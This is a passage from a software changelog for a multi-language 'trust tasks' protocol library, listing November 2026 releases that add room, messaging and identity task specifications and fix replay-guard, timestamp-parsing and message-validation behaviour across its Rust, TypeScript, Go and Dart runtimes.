  holder of `admin` and the host, and vtc/rooms/community/create and
  update carried no such member, so every community room waited a
  randomised few seconds before each rooms/changed signal however its
  members used it.

  - create 0.5 takes an optional `signalDelay` (absent = randomised),
    records it in the room's host record and always echoes it. A `none`
    create is audited with the create.
  - update 0.4 takes an optional `signalDelay`, applied to the host record
    with the other details, together or not at all; a change of the delay
    alone is a change (audited, details timestamps move) that needs no
    profile write. It touches no watch.
  - get 0.5 always serves the room's `signalDelay`.
  - Both writes refuse `signalDelayNotPermitted` when the community's
    governance as host keeps the delay everywhere, applying nothing.
  - A surface offering `none` SHOULD say what it gives up.

  Links to create 0.4, update 0.3 and get 0.4 move to the new versions.

## 0.31.2 — 2026-11-17


### Added

- **vta/dids**: List, get and methods for every identity a VTA holds; method-neutral context deletion (#1332)

A VTA holds identities of several methods, and the only way to ask which
  was once per method: vta/webvh/dids/list, vta/webs/dids/list. Every client
  asked only the methods it knew about, so a VTA whose identities were all
  did:webs reported none, and a new method would add a question to every
  client.

  - vta/dids/_shared/0.2: CONVENTIONS §20 (every identity: which are
    summarised, who sees what, the summary, methods), DidSummary and
    MethodInfo, a did:key profile, and a Summary details heading in each
    profile. §3.1's level-1 refusal is scoped to the key-role tasks.
  - vta/dids/list/0.1, get/0.1, methods/list/0.1.
  - vta/contexts/update-did/1.2: the DID must be one the VTA holds in that
    context (notHeld), and its class may be the context's (didClassConflict).
  - vta/contexts/delete/1.2: every DID in the subtree is deleted as its
    method's delete task deletes it, host work settled first. 1.1 named
    did:webvh only, so a did:webs record was removed while its key event log
    stayed published as a live identity.
  - vta/contexts/preview-delete/2.0: `dids` (every method) replaces
    `webvhDids`, which left did:webs out of the confirmation.
  - vta/webvh/dids/list/1.0 and vta/webs/dids/list/0.1 retired in favour of
    vta/dids/list/0.1.

  Bindings regenerated for all four languages.

- **vtc/storage/credentials/recipient**: Add vtc/storage/credentials/recipient/0.1 (#1329)

A room-hosting administrator's client asks the community for the key a
  vtc/storage/credentials/set sealed block is sealed to: the Ed25519 key it
  opens with, as its did:key, and the verification method in its DID
  document that publishes it.

  A client that cannot resolve and verify the community's DID could not
  seal at all. A browser console reading a did:webs would need KERI
  verification, and a hosted did:webvh would need a log from another
  origin. The VTC console read only the same-origin did.jsonl, which a
  did:webs community never serves. The answer comes over the same
  authenticated channel the credential then goes over, and is the same
  for every DID method. `notPublished` covers a key the community's
  document no longer lists, so nothing is sealed past a rotation.

  credentials/set 0.3's sealed-block definition and `related` now point
  at it (prose only).

## 0.31.1 — 2026-11-17


### Added

- **vtc/community/logo**: Add vtc/community/logo/update/0.1 and vtc/community/logo/show/0.1 (#1324)

* feat(vtc/community/logo): add vtc/community/logo/update/0.1

  An administrator hands the community a new logo, which the community
  re-encodes, strips of metadata and stores in place of the one it holds;
  `image: null` removes it. The answer is the stored re-encoding's digest,
  media type, size and dimensions.

## 0.31.0 — 2026-11-14


### Added

- **messaging**: Wake a device through its own mediator, and end-to-end delivery receipts (#1297)

Two gaps in getting a document to a device that is on another mediator
  or has no agent of its own.

  Waking (messaging/wake/set 0.1, messaging/wake/request 0.1):
  - messaging/wake/set: an account gives its own mediator the opaque
    WakeHandle its push gateway issued, or clears it (absent = clear). The
    mediator never holds a token. Response { wakeCapable }.
  - messaging/wake/request: a sender that has just queued mail for a DID
    asks that DID's mediator to ring, naming the queued messages by their
    stored ids (<= 8). Contentless. The mediator rings (push/wake, as
    itself) only when the account has a handle, every id is queued for it,
    fresh (10 min) and undelivered, the stored sender is the requester
    where the envelope reveals one, the requester is not blocked, the
    account is offline, no id has rung before, and per-(sender, addressee)
    and per-addressee limits hold. Requests may arm for 120 s. The response
    is always {} so it is not a presence oracle. Proof REQUIRED.
  - push/register 0.3: `selfControl` lets a device with no controller VTA
    register as its own controller, with an initial allowlist (normally its
    mediator), under gateway policy (push/register:selfControlRefused).
    Exactly one of controllerVtaDid / selfControl.
  - push binding 0.1 (draft, in place): §3.5 sender-requested,
    mediator-triggered wake; self-controlled handles in §3.3.

  Receipts (messaging/receipt 0.1, TSP binding 0.2):
  - messaging/receipt: a fire-and-forget Trust Task { confirms } the
    recipient's delivery layer sends to the transport-authenticated sender
    once it durably holds a message that asked for a receipt. Requested,
    never automatic; may be declined; settles only from the addressed
    party; never answered. A transition section accepts the earlier
    https://affinidi.com/delivery/1.0/receipt body alongside it.
  - TSP binding 0.2: optional `deliveryId` envelope member requests a
    receipt; envelope type unchanged, so 0.1 and 0.2 interoperate.
  - DIDComm binding 0.2 (draft, in place): §2.1, a `delivery_id` header
    requests a receipt (not `thid`, which §3.1 gives to threadId).

  Regenerates the Rust, TypeScript, Go and Dart bindings.

- **rooms**: Load-older paging by version (records/list 0.8, keys/browse 0.6) and host size limits in rooms/info 0.5 (#1289)

rooms/records/list 0.8 adds `beforeVersion`, an exclusive upper bound on
  `version` that mirrors `sinceVersion`. Under `newestFirst` (0.7) it lets a
  reader showing a conversation from its head ask for the records before the
  oldest one it holds by naming that version, with no cursor to keep: the
  cursor is the host's, short-lived and lost with the client's state. It
  applies under either order, and a cursor now belongs to the bounds as well
  as the order it was issued under. Not `extends: "0.7"`: a 0.7 host that
  pruned the bound would answer "load older" with the room's head.

  rooms/keys/browse 0.6 passes `beforeVersion` through for a member whose
  surface reaches the room only through their key holder, and answers
  `hostRefused` rather than drop the bound against a host without
  records/list 0.8.

  rooms/info 0.5 (`extends: "0.4"`) adds two optional response members so a
  client can refuse before it writes: `maxRecordDocumentBytes`, the largest
  rooms/records/put document the host accepts (its own per-record limit,
  refused with `recordTooLarge`, never above put 0.6's declared 2 MiB), and
  `maxChunkSize`, the largest proxied chunk it admits at its own size. File
  limits and the member's allowance were already in the response (`limits`,
  `usage.member.limits`).

  Requested by a wallet integrator (OpenVTC/verifiable-trust-infrastructure#2294,
  points 3 and 4). `order` itself shipped in records/list 0.7 / keys/browse
  0.5 (#1088) and put's `maxDocumentBytes` in records/put 0.6 (#1252).

- **chat/direct**: A message from one person to another, rewritable by its author (chat/direct/message/0.1) (#1066)

* feat(chat/direct): a message from one person to another, rewritable by its author (chat/direct/message/0.1)



### Build & CI

- **cli**: Build the release binaries for Linux and Windows only, until macOS runners are available (#1293)


### Fixed

- **rs,https,ts,go,dart**: Refuse a document that marks an unrecognized ext namespace critical (#1256)

* fix(rs,https,ts,go,dart)!: refuse a document that marks an unrecognized ext namespace critical

  SPEC §4.5.2 rule 4: a consumer that does not recognize a namespace named in
  extCritical MUST NOT process the document and MUST reject it with
  unsupportedExtension. No runtime read the member, so a document whose payload
  type does not model it was processed as if the namespace were absent.

  Each runtime gains a check (check_critical_extensions, checkCriticalExtensions,
  CheckCriticalExtensions) that walks the payload as received alongside its
  schema, applies rules 1, 2 and 4, and runs in every consume pipeline after
  the proof and per-specification checks and before the item-11 record. The
  recognized namespaces are a new consume-checks option, empty by default.
  Shared vectors in fixtures/consume/ext-critical.json pin the four together.

- **chat/direct**: Describe the oneOf members of message/0.1 and regenerate its bindings (#1295)

* fix(chat/direct): describe the oneOf members of message/0.1 and regenerate its bindings

  #1066 merged with five undescribed payload members, which the description
  ratchet refuses, and with TypeScript, Go and Dart bindings generated before
  the front matter's maxDocumentBytes. Describe the members and regenerate.

## 0.30.0 — 2026-11-13


### Added

- **messaging/queue/purge**: 0.1 gains storedBefore and selectedAt to pin a confirming purge to its dry run (#1288)
- **rooms/records/put**: 0.6 declares a 2 MiB document bound (#1252)

* feat(rooms/records/put): 0.6 declares a 64 KiB document bound

  rooms/records/put/0.6 extends 0.5 and changes no member. Its front matter
  declares maxDocumentBytes.request: 65536, the bound a deployed host already
  enforces, so hosts stop disagreeing on the largest record and a room can move
  between them without stranding records; larger content goes through files.
  Adding the bound to 0.5 in place would have narrowed what a 0.5 host must
  accept. The response declares no bound.

  Rust, TypeScript, Go and Dart regenerated; earlier versions now carry
  "superseded by rooms/records/put/0.6".

- **rs,build,ts,ts-gen,go,dart**: Emit only the $defs each schema constant reaches (#1243)

* feat(rs,build,ts,ts-gen,go,dart): emit only the $defs each schema constant reaches

  Each generated request and response schema constant now keeps only the root $defs its root reaches: the request drops Response and what only the response uses, the response document drops what only the request uses. Registry bundles are unchanged, so no pinned digest moves. Types are still generated from the whole schema.

  trust-tasks-rs packages at 10,037,990 bytes (9.57 MiB) against 10,349,753 (9.87 MiB) before.

- **ts, ts-gen**: Type generated schema constants as JSON Schema instead of literal types (#1236)

* feat(ts, ts-gen)!: type generated schema constants as JSON Schema instead of literal types

  Both TypeScript generators (scripts/build-ts-bindings.mjs and trust-tasks-ts-gen) now emit PAYLOAD_SCHEMA and RESPONSE_PAYLOAD_SCHEMA as `{ readonly [key: string]: unknown }` instead of `as const`. The literal type repeated every schema in full in each declaration file, and nothing reads it at the type level: the runtime takes schemas as `unknown`. SPEC.payloadSchema and RESPONSE_SPEC.payloadSchema follow. An index signature is used rather than Readonly<Record<...>> because some schemas define their own type named Record.

  The declaration files of @openvtc/trust-tasks shrink from 69.1 MB to 9.8 MB, and the package unpacks to 42.6 MB instead of 101.4 MB.

- **messaging/mux**: Admin-list, admin-revoke and admin-revoke-all for operators (#1234)

Adds three administrator tasks (0.1, draft) for DID multiplexing, the
  operator side of the mediator design's §7.8:

  - messaging/mux/admin-list: list stored grants by principal DID, member
    DID or both (one is required), paged, in every state, without the
    signed statements; with `member`, the member's current epoch.
  - messaging/mux/admin-revoke: revoke grants of other accounts by
    principal, member, both, or member + grantIds; a bounded batch per
    request (`limit`), with an exact `remaining` count; synchronous detach,
    replay floors raised, detached events and grantsRevoked notices with
    reason `admin`.
  - messaging/mux/admin-revoke-all: advance a member DID's epoch without
    its signature, naming the current epoch so a replay is inert; same
    state change as revoke-all, reported with reason `admin`.

  admin-list admits the admin, rootAdmin and mediator account types, as
  messaging/mux/connections does. The two destructive tasks admit admin and
  rootAdmin only, and refuse an admin whose target member or principal is a
  rootAdmin account with <slug>:protectedAccount, as messaging/account/remove
  protects root admins. No shared-schema change: DetachReason,
  MemberChangeReason and the grantsRevoked notice already carry `admin`.
  Regenerates the Rust, TypeScript, Go and Dart bindings.



### Build & CI

- **cli**: Attach prebuilt trust-tasks binaries to each CLI release (#1260)

publish.yml calls the new cli-binaries.yml with the tag release-plz reports
  for trust-tasks-cli (a tag pushed by GITHUB_TOKEN starts no workflow). It
  builds Linux x86_64/aarch64, macOS x86_64/aarch64 and Windows x86_64, and
  attaches the archives, .sha256 files and SHA256SUMS to the GitHub Release.
  cargo binstall metadata names the same assets. GETTING-STARTED and the TS,
  Go and Dart READMEs gain an install section and a what-you-bring table.



### Documentation

- Move the developer guide out of CLAUDE.md (#1261)

CLAUDE.md had become the de-facto developer guide. Its content moves, verbatim, to docs/DEVELOPMENT.md (layout, build and regenerate commands, the CI-check table, hand-maintained lists, generator independence, releasing and versioning, bundles, lifecycle, extends, instants, routing consumers, declared error codes, maxDocumentBytes, the toolchain) and per-library notes in docs/packages/{rust,typescript,go,dart}.md. CONTRIBUTING.md becomes a contributor guide (DCO, PR titles, what to run, review) above the unchanged CLA text. CLAUDE.md is now a short index of the must-not-forget rules, each linking to its section. libraries.js, the fifth hand-maintained list, is documented.



### Fixed

- **rs,ts,ts-tsp,proof,didcomm,didcomm-v1,tsp,dart-didcomm,dart-tsp,go-didcomm,go-tsp**: Message bindings enforce document size bounds; shared extends routing vector (#1263)

Size bounds (#1121). GuardedConsumer::consume_body and
  consume_body_dispatched, the inbound half of the DIDComm, DIDComm v1 and
  TSP consumers, now hold a body to its specification's declared
  maxDocumentBytes (SPEC §12.4) and refuse a larger one malformedRequest. The
  refusal comes after the envelope has authenticated the sender, goes to that
  sender, and is made before the item-11 record is written. The size is the
  body's compact JSON text, because those stacks hand over a decoded body. A
  specification that declares no bound gets no default bound.
  consume_inbound and consume_dispatched used to hold a document read forward
  along extends to the implemented version's bound. They no longer do, because
  a later version may declare a larger bound. The Dart DIDComm and TSP
  consumers and the TypeScript TSP consumer now apply the same rule. The
  TypeScript consumer reads SPEC.maxDocumentBytes defensively, since core
  0.29.0 does not carry it yet.

  Extends (#1117). trust-tasks-go/didcomm and trust-tasks-go/tsp now require
  the published core v0.11.0, use ReadForSpecWith, and take an optional
  Consumer.Extends lookup that is passed through to ConsumeOptions.Extends.
  They already pass the received bytes as ConsumeOptions.Received, so size
  bounds take effect there once they require a core that carries #1251's
  check, which v0.11.0 predates.
  A new shared vector, fixtures/consume/extends-routing.json, is run by all
  four runtimes. It found that TypeScript's readForSpec refused the
  implemented version's own #request Type URI as unsupportedType; that is now
  fixed.

  Proof (#1092). verify_raw no longer clones the whole document (or the
  proof) to drop `proof`. It serialises a borrowed view without that member.
  The byte-for-byte fixtures still pass.

- **rs,ts,go,dart,go-didcomm,go-tsp,ts-tsp**: Settle the open runtime parity rows (#1251)

* fix(rs,ts,go,dart): settle the open runtime parity rows

  Replay guard: a capacity below one takes the default capacity in all four
  libraries. Rust's InMemoryReplayGuard::new(0) no longer panics and the
  TypeScript constructor no longer throws RangeError; Go and Dart already
  defaulted. Moving the two to the default only relaxes them.

- **rs,ts,go,dart**: Issue an error response as the consumer, not as the rejected document's recipient (#1249)

SPEC §8.1 makes an error response's issuer the consumer that emitted it. All four runtimes copied the rejected document's in-band recipient into it, which is unchecked for a refusal raised before item 5 and, under wrongRecipient, is by definition another party. The transport-level reject now sets the issuer to the transport's own identity where it has one; with none, it keeps the in-band recipient except under wrongRecipient, where it leaves the issuer out.

## 0.29.0 — 2026-11-12


### Added

- **messaging/mux/ack**: Acknowledge frames on the mux connection they were delivered on (0.1) (#1174)

* feat(messaging/mux/ack): acknowledge frames on the mux connection they were delivered on (0.1)

- **vta/dids**: Key assurance levels — create/1.1 and upgrade/1.0, recovery only at level 3, threshold custodians (#993)

* feat(vta/dids): key assurance levels — create/1.1 and upgrade/1.0, recovery only at level 3, threshold custodians

  Key roles were all-or-nothing: every key-role identity needed an external
  recovery key, and an identity without roles was not served at all. The VTI
  specification now gives every service DID a key assurance level its operator
  chooses (VTI-KEY-194): 1 single key, 2 role-separated, 3 recoverable.

  - vta/dids/create/1.1: `assuranceLevel` (2 or 3) is required;
    `recoveryCommitment` is required at level 3 and refused at level 2; a level-3
    identity under a method with witnesses needs one (witnessRequired); a
    template MAY set a level floor (assuranceLevelBelowTemplate). create/1.0 is
    released, so the changed shape is a new version rather than an in-place edit.
  - vta/dids/upgrade/1.0 (new): raise an identity's level in place, from 1 to
    2 or 3 or from 2 to 3, with fresh keys for every tightened role; never lower.
    `previousKeys` is retire (RECOMMENDED), revoke, or, from level 1, keep.
  - _shared/0.1 (additive): KeyAssuranceLevel, RecoveryCustodian and its kind,
    ThresholdRecoveryCommitment (a condition over whole keys, VTI-KEY-210–221),
    the declareAssuranceLevel change, the roleKeysInBackups warning; CONVENTIONS
    §3.4 (levels and the `keyAssurance` member), §3.5 (raising), §5.6–§5.7
    (recovery custodians, threshold custodians), §19, two family error codes
    (assuranceLevelMismatch, witnessRequired), and level-scoped custody, witness
    and approval rules.
  - 1.0 tasks, additively: keys/rotate gains `useRecoveryKey` and
    `recoveryProof`; keys/list reports `assuranceLevel`; keys/revoke
    `scope: boundary` and recover are level 3 only; update refuses
    `keyAssurance` and the removal of a level-3 identity's last witness.
  - Method profiles: did:webvh names the recovery commitment in
    `state.keyAssurance`; did:webs maps the levels onto its next-key threshold,
    every rotation exposes K and commits a fresh K′.
  - vta/webs/dids/create/0.2 now links vta/dids/create/1.1.

  Rebased onto main as one commit (was five, including a merge of main).
  Bindings regenerated (Rust, TS, Go, Dart).

- **vta/webs/dids/create**: DID classes, service DIDs and DID templates (0.2) (#1159)

create 0.2 takes a required didClass (relationship, persona or service,
  VTI-KEY-190 - 193) and records it. A service did:webs - the durable identity
  of the VTA, a VTC, a VTN, a host service or an integration - is allowed at
  level 1 as an optional, alpha method (VTI-KEY-001 / VTI-KEY-003 as being
  amended, dtgwg-vti-spec#120), enabled separately in the VTA's configuration
  (serviceDidNotPermitted when it is off); didClassConflict holds VTI-KEY-193.

  A DID may be shaped by a DID template (template, templateContext,
  templateVars), exclusive of the explicit service and alias members. The VTA
  renders it and maps its document onto the did:webs derivation: one Ed25519
  signing key in authentication and assertionMethod, one designated X25519 key
  agreement key, designated services and aliases; anything else is refused
  with templateNotRepresentable (details.reason, details.members), and
  templateNotFound / templateVarsInvalid as for the other template consumers.

  Family conventions move to vta/webs/_shared/0.2 (CONVENTIONS.md section 1
  rewritten for classes and service DIDs, section 9 the template mapping;
  webs-records adds WebsDidClass and an optional didClass on the record).
  0.1 is unchanged and now superseded.

  Bindings regenerated for Rust, TS, Go and Dart.

- **rooms/watch**: A live watch for an open conversation (0.2), and rooms/keys/watch 0.2 (#1087)

* feat(rooms/signal-delay/set): a room may turn off the watch signal's randomised delay (0.1), served by rooms/info 0.4

  A host waits a randomised few seconds before sending a rooms/changed
  signal (producer item 4), so that a signal's time does not mark one
  write. In a room used as a conversation that is a few seconds between
  one member writing and another seeing it, on every message.

  rooms/signal-delay/set/0.1 lets a holder of `admin` set the room's
  signal delay to `randomised` (the default) or `none`. It is the room's
  setting, not a watcher's: an undelayed signal lets a party who sees both
  the write reach the host and the signal leave it match the two, which
  gives away every writer, so one watcher cannot opt out for itself. The
  request carries a reason and a proof; the host audits each change and
  may refuse a setting its governance will not apply
  (`signalDelayNotPermitted`). A room can choose only whether there is a
  delay, never its interval.

  rooms/info/0.4 serves `signalDelay` to every member, always present.
  rooms/changed/0.1 producer item 4 applies the setting the host serves
  and never a watcher's preference, and its Correlation section says what
  `none` gives up. `SignalDelay` is a new definition in
  rooms/_shared/0.2. Links to rooms/info/0.3 move to 0.4.

- **rooms/signal-delay/set**: A room may turn off the watch signal's randomised delay (0.1), set at rooms/create 0.3 and served by rooms/info 0.4 (#1084)

* feat(rooms/signal-delay/set): a room may turn off the watch signal's randomised delay (0.1), served by rooms/info 0.4

  A host waits a randomised few seconds before sending a rooms/changed
  signal (producer item 4), so that a signal's time does not mark one
  write. In a room used as a conversation that is a few seconds between
  one member writing and another seeing it, on every message.

  rooms/signal-delay/set/0.1 lets a holder of `admin` set the room's
  signal delay to `randomised` (the default) or `none`. It is the room's
  setting, not a watcher's: an undelayed signal lets a party who sees both
  the write reach the host and the signal leave it match the two, which
  gives away every writer, so one watcher cannot opt out for itself. The
  request carries a reason and a proof; the host audits each change and
  may refuse a setting its governance will not apply
  (`signalDelayNotPermitted`). A room can choose only whether there is a
  delay, never its interval.

  rooms/info/0.4 serves `signalDelay` to every member, always present.
  rooms/changed/0.1 producer item 4 applies the setting the host serves
  and never a watcher's preference, and its Correlation section says what
  `none` gives up. `SignalDelay` is a new definition in
  rooms/_shared/0.2. Links to rooms/info/0.3 move to 0.4.

- **rooms/records/list**: Newest-first listing for a conversation's head (0.7), and rooms/keys/browse 0.5 (#1088)

Chat clients open a conversation at its newest messages, but a room
  listing only paged forward from sinceVersion, so a client opening a room
  with tens of thousands of records had to page from the start.

  rooms/records/list 0.7 adds an optional `order` (`oldestFirst`, the
  default, or `newestFirst`), defined once as `ListOrder` in
  rooms/_shared/0.2. Newest first returns rows in descending version;
  sinceVersion still bounds from below; tombstones and lastPrune are
  unchanged; a cursor is valid only under the order it was issued for
  (invalidCursor otherwise). The spec states what makes it correct for chat
  although edits move a record's version: a newest-first listing whose
  lowest version is V holds every record whose current version is above V,
  so every message created since V; a reader orders by createdAt, not by
  row order. A record changed mid-listing moves above the listing's first
  row, so a catching-up reader takes the first page's highest version as
  its watermark, and only after reading to the end.

  rooms/keys/browse 0.5 passes `order` through, and adds `maxPages`,
  `cursor` and response `nextCursor`: a 0.4 recipient always reads the
  host's listing to its end, so order alone would still read the whole
  room before answering. The MemberProfile "Near the room's head" rule
  now says how a newest-first reader finds names (500 rows below the
  earliest record it shows reach at least 500 versions).

- **rooms/keys/read-marker**: A member's read marker kept by their key holder, so every device agrees on unread (0.1), and rooms/keys/list 0.3 (#1086)

rooms/changed 0.1 counts unread messages against a read marker that was each
  client's own, so a member's phone and laptop disagreed about what is unread and
  a notification read on one device stayed on the other.

  - rooms/keys/read-marker/set 0.1: a member's client tells their key holder
    where the member has seen a room up to (room version + host createdAt of the
    newest message seen). The marker only moves forward (greater version; at equal
    version, later createdAt) unless `rewind: true` ("mark as unread"); the answer
    is the marker in force and `moved`, so racing devices converge without a
    precondition. Acting as the member, delegates refused, notHeld as for
    rooms/keys/label. Idempotent; retry class two.
  - rooms/keys/read-marker/moved 0.1: one-way, key holder to the member's other
    clients holding a rooms/keys/watch on the room as that member (never the
    setter), so a device can clear a notification.
  - rooms/keys/list 0.3: each entry may carry `readMarker`, returned under
    includePersonal beside the personal label.
  - ReadMarker in rooms/_shared/0.1/read-marker.schema.json.
  - rooms/changed 0.1 (draft, prose): a reader MAY keep its marker with its key
    holder; it is still never sent to the host, the room or another member.

- **messaging/mux**: Connections, an administrator's view of live mux connections (#1083)

Adds messaging/mux/connections/0.1: an administrator lists a mediator's live mux connections — principal, wire (didcomm | tsp), openedAt, exact memberCount, and members with source, grantId, scope, expiresAt and deliveryActive — paged by cursor/limit with a per-page member budget that splits a large connection across pages, and a required coverage (allInstances | thisInstance) so a horizontally scaled mediator never implies completeness it lacks. Regenerates the Rust, TypeScript, Go and Dart bindings.



### Documentation

- Fix drifted counts, release runbook, licences and stale examples across the four libraries (#1224)

* docs(getting-started): move the worked example to acl/grant/0.3 and stamp issuedAt with issued_at_now()

  The example pinned acl/grant/0.2, superseded by 0.3, and stamped issuedAt
  with chrono::Utc::now(), the full-precision form #970 removed from the
  libraries. The TS consumer example wrote toISOString() milliseconds into
  document fields the same way. The dependency snippet now uses cargo add,
  so it cannot name a stale version, and §4.4 describes the shared version
  group instead of versions from 0.14.

- **vta/webs**: Every node resolves did:webs; drop the resolvedMethods gate (#1180)

Follows dtgwg-vti-spec#123: did:webs is a method every VTI node resolves
  (VTI-KEY-003) and VTI-KEY-008 is withdrawn. vta/webs/_shared/0.2 CONVENTIONS
  §1 and §9.2, vta/webs/dids/create/0.2 and the vta/dids webs method profile no
  longer tell a node to check a peer's resolvedMethods or to keep a did:webvh
  identity for peers that have not declared did:webs. resolvedMethods in a
  template stays ignored, not refused. Prose only; no schema changes.



### Fixed

- **runtime**: Bound the work of pruning a payload read forward along extends (#1209)

* fix(runtime): bound the work of pruning a payload read forward along extends

  Pruning a later version's payload to the implemented version's schema runs
  before any proof is checked. Its cost could grow exponentially with the
  payload's nesting depth: in TypeScript, choosing a oneOf/anyOf branch pruned
  the whole subtree once per branch, at every level; in all four runtimes, a
  recursive member named from more than one place (properties and an allOf
  branch) was pruned once per place, at every level.

  Each runtime now gives a prune at most 100,000 steps plus 64 per value in
  the payload. readForSpec (TS), ReadForSpec (Go), readForVersion (Dart), and
  read_as, the dispatchers and consume_dispatched (Rust) refuse a payload
  that needs more as malformedRequest, saying why. prunePayload /
  prune_payload on their own return the payload untouched instead.

  TypeScript also remembers, for the rest of a walk, the branch chosen for
  each value and the structural matcher's answers, so a value under nested
  oneOfs is decided once rather than once per enclosing branch, and compiles
  each patternProperties pattern once per walk.

- **ts-gen**: Generate locks that pin acl/grant/0.3, and move the consumer apps to it (#1229)

* fix(ts-gen): accept a bare component's numbered intersection parts

  A component whose schema has a type beside an anyOf (acl's Purpose, from
  acl/_shared/0.3) compiles to Purpose = Purpose1 & Purpose2. A lock that
  reaches one shape of Purpose names it bare, and the counter-suffixed
  duplicate check then refused its own parts, so any lock pinning
  acl/grant/0.3 failed to generate. The package names it Purpose_AclV0_3
  over the whole registry and never hit it; build-ts-bindings.mjs gets the
  same exclusion so the two checks stay diffable.

- **ts**: Stop shipping src and source maps in the npm package (#1227)

The tarball carried src/ (the generated .ts sources) alongside dist/, plus a .js.map and .d.ts.map per module pointing into it. Drop src from files and turn off sourceMap/declarationMap for the published build; the test build keeps source maps for stack traces. Part of #1107.

- **ts,go,dart,rs**: Whole-second capability-client issuedAt, tested Dart core floors, TS default export condition, Go schema caching (#1214)

* fix(dart-capability-client,go-capabilityclient,go-didcomm): stamp issuedAt in whole seconds and fail on entropy failure

  The Dart capability client stamped issuedAt with toIso8601String (full
  precision); it now uses the core's systemClock. The Go port now stamps
  through trusttasks.SystemClock. The TS port already stamped whole seconds.

  The Go capabilityclient and didcomm UUIDv4 generators ignored crypto/rand
  errors and would mint an all-zero id; they now panic, as tsp's does.

- **dart-https**: Advertise the expiry horizon, and pin all four runtimes' freshness to shared vectors (#1212)

* test(runtime): shared freshness vectors run by all four runtimes

  fixtures/consume/freshness.json pins SPEC §7.2's acceptance window (items 4
  and 13, *Bounding the record*): now / policy / issuedAt / expiresAt to a
  verdict and, for an accepted document, the replay record's expiry. It covers
  a stated expiresAt replacing the maximum age, the 30-day expiry horizon and
  its clamp on the record, a zero horizon, the half-open edges to the
  millisecond, skew on both sides, a missing issuedAt with and without
  requireIssuedAt, offsets, fractions and calendar-invalid timestamps, and
  holds each runtime's default and consequential policies to the same values.

  Run by trust-tasks-rs (tests/freshness_vectors.rs), @openvtc/trust-tasks
  (test/freshness-vectors.test.ts), trust-tasks-go
  (trusttasks/freshness_vectors_test.go) and trust_tasks
  (test/freshness_vectors_test.dart). The Rust workflow now runs on a change
  under fixtures/, which its integration tests read.

- **rs,ts,go,dart,proof,ts-proof,go-proof,dart-proof**: Refuse out-of-range timestamp fields instead of rolling them over (#1210)

issuedAt and expiresAt, and a proof's created, are now read with every
  field range-checked after the shared pattern: month 1-12, a day the month
  has, hour 0-23, minute and second 0-59 (no leap second), and an offset of
  at most 23:59 (14:00 for a proof's dateTimeStamp, as for expires).

  Before, the four runtimes disagreed on the same bytes. TypeScript's
  Date.parse read 2026-02-30 as 2 March and 24:00 as the next day; Dart's
  DateTime.tryParse rolled 2026-13-45T25:61:61Z over into 2027 and took any
  offset; Rust's chrono read :60 as a leap second and accepted a space for
  the T; Go's time.Parse accepted +24:00 and +23:60. In the TypeScript proof
  verifier a regex-valid but unparseable created (month 13) gave NaN, which
  never compares later than the clock-skew horizon, so it was accepted.

  New shared vectors: fixtures/consume/timestamps.json, run by all four
  runtimes, and five correctly signed created-* proof vectors.

- **messaging/mux/ack**: NotPermitted only for a member whose mail the connection reads (0.1) (#1179)
- **rs,ts,go,dart**: The in-memory replay guard refuses when full instead of dropping live records (#1163)

* fix(runtime): the in-memory replay guard refuses when full instead of dropping live records

  InMemoryReplayGuard (Rust, TypeScript, Go, Dart) made room for a new id by
  dropping the least-recently-used record, whether or not that record was
  still inside its retention window. A document whose record was dropped that
  way was then accepted again inside its window, with nothing logged.

  - When every slot holds a live record, a claim for a new id now fails
    (Rust ReplayGuardError, TS ReplayGuardFullError, Go ErrReplayGuardFull,
    Dart ReplayGuardFullException), which the pipeline answers `unavailable`
    (retryable). Records whose window has closed are reclaimed first; a
    record is never dropped to make room. Duplicates and conflicts are still
    recognised while full.
  - The default capacity is 100 000 live records (was 10 000), documented as
    a ceiling on distinct documents per retention window, and exported as
    DEFAULT_REPLAY_CAPACITY / DefaultReplayCapacity / defaultReplayCapacity.
  - TypeScript, Go and Dart gain the expiry horizon Rust already had
    (`expiryHorizonMs` / `ExpiryHorizon` / `expiryHorizon`, 30 days in the
    consequential policy): a stated expiresAt bounds the acceptance window in
    place of the maximum age, up to issuedAt + horizon, and the retained
    record's expiry is clamped to the same instant, so a producer can no
    longer pin a record indefinitely with a distant expiresAt.

- **messaging/mux/ack**: An id held for a DID off the connection is notFound (0.1) (#1176)
- **rs,ts,go,dart**: Refuse a document whose type is not the spec it is consumed under (#1162)

* fix(runtime): refuse a document whose type is not the spec it is consumed under

  The typed consume functions took the document's payload type, or a spec
  policy, as given and never compared the document's `type` with it. A
  document of another specification whose payload happened to fit was run
  under the consumed spec's policy and handler, and answered as its own type.
  SPEC §7.2 item 3 assigns that check to the consumer.

  Each runtime's typed path now checks it before any other step, so a refused
  document never reaches the item-11 record:

  - accepted: the spec's own Type URI (`#request` and no fragment alike), or a
    later version of the same specification and variant whose declared
    `extends` chain reaches it (SPEC §5.2);
  - `unsupportedVersion`: the same specification and variant at any other
    version;
  - `unsupportedType`: anything else — another slug, the same slug under
    another authority or form, the `#response` variant, or a `type` that is not
    a Type URI.

- **runtime**: Release the item-11 claim when a handler does not return, and end the acceptance window where the record does (#1175)

* fix(runtime): release the item-11 claim when a handler does not return, and close the window where the record expires

  A handler that panicked (Rust, Go) or whose future was dropped mid-await
  (Rust: a request timeout, a client disconnect) left its item-11 claim in
  flight until the record expired, so every resend of the document was
  absorbed as an in-flight duplicate and never ran. The claim is now
  released on those paths exactly once:

  - Rust: `consume_core` holds the claim in a drop guard across the handler
    await. A panic or cancellation releases it through the new defaulted
    `ReplayGuard::release_abandoned` (synchronous, as it runs from a
    destructor); a returned handler settles it as before. The default polls
    `release` once; `InMemoryReplayGuard` releases directly.
  - Go: a deferred release covers a panicking handler without recovering, so
    the panic continues unchanged. Release and settle run on a context
    detached from the request's cancellation (bounded at five seconds), so a
    store-backed guard is not handed an already-cancelled context.
  - Dart: when the response encoder throws after the handler returned, the
    claim is settled with no cached response before the error is rethrown,
    rather than left in flight. The effect happened, so a resend is absorbed.
  - TypeScript already released the claim on a throwing handler.

  The acceptance window over `issuedAt` (and the expiry horizon in Rust) now
  ends exclusively, at the instant `recordExpiry` returns, in all four
  runtimes. A guard drops a record once `retainUntil <= now`, while a
  document was still accepted at exactly `retainUntil`, so at that instant
  it could be accepted with no record and executed again. The window is now
  half-open, as `expiresAt` already was.

  The shared `fixtures/consume/item11-digest.json` vectors gain an optional
  per-case `secondAt` and two boundary cases, run by all four runtimes.

- **runtime**: Digest item 11 over the received document, and check envelope types and nesting depth (#1171)

* fix(runtime)!: digest item 11 over the received document, and check envelope types and nesting depth

  Item 11's duplicate-execution digest is now taken over the document as
